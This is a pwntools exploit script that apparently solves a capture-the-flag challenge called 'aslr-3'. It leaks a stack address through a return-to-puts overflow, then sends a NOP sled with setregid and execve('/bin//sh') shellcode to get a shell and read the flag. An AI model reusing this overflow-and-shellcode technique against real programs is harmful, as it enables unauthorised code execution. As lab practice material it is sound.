from pwn import *
import re

context.arch = 'i386'

io = process('./aslr-3')
elf = ELF('./aslr-3')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')

puts_plt = elf.plt['puts'] # Address doesn't change
puts_got = elf.got['puts'] # GOT is where randomized addresses are
main_addr = elf.symbols['main'] # Used so that leaks can be used on 2nd payload

offset = 140
payload = b"A" * offset
payload += p32(puts_plt)
payload += p32(main_addr)
payload += p32(puts_got)

# start the leak
io.sendafter(b"type your name:", payload)
io.sendlineafter(b"want to print?", b"160")
io.recvuntil(b"Hello " + b"A" * offset)
io.recv(12)

# get the addresses
leaked_stack = u32(io.recv(4))
buffer_addr = leaked_stack - 0xa8

# 32-bit shellcode from the earlier challenges
shellcode_asm = '''
    .att_syntax
    push $50
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f2f
    push $0x6e69622f
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
'''

shellcode = asm(shellcode_asm)
nop_sled = b"\x90" * 32 # padding
payload2 = nop_sled
payload2 += shellcode
payload2 = payload2.ljust(offset, b"A") # I used this to account for nop sled
payload2 += p32(buffer_addr)

io.sendafter(b"name: ", payload2)
io.sendlineafter(b"print?", b"160")

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
